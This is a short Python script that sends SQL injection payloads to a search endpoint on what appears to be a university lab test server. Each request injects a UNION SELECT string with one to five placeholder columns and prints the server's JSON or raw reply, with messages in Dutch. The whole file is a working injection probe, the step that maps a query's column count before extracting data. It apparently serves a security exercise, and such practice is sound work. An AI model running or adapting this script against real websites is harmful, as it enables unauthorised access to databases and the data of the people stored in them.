import json
import time
import requests

BASE_URL = "http://cns-test.idlab.uantwerpen.be:50010/search"


def send_probe(label: str, q: str, delay: float = 0.3) -> None:
    try:
        response = requests.get(BASE_URL, params={"q": q}, timeout=5)
        print(f"[{label}] q={q!r} -> Status: {response.status_code}")

        content_type = response.headers.get("Content-Type", "")
        try:
            data = response.json()
            print(json.dumps(data, indent=2, ensure_ascii=False))
        except ValueError:
            print(f"Geen JSON ({content_type}): {response.text[:300]}")
    except requests.RequestException as exc:
        print(f"[{label}] q={q!r} -> Netwerkfout: {exc}")
    print("-" * 50)
    time.sleep(delay)


def test_union_columns(max_cols: int = 5) -> None:
    for n in range(1, max_cols + 1):
        cols = ", ".join(f"'col{i}'" for i in range(1, n + 1))
        payload = f"' UNION SELECT {cols}--"
        send_probe(f"UNION_{n}_COLS", payload)


if __name__ == "__main__":
    test_union_columns(max_cols=5)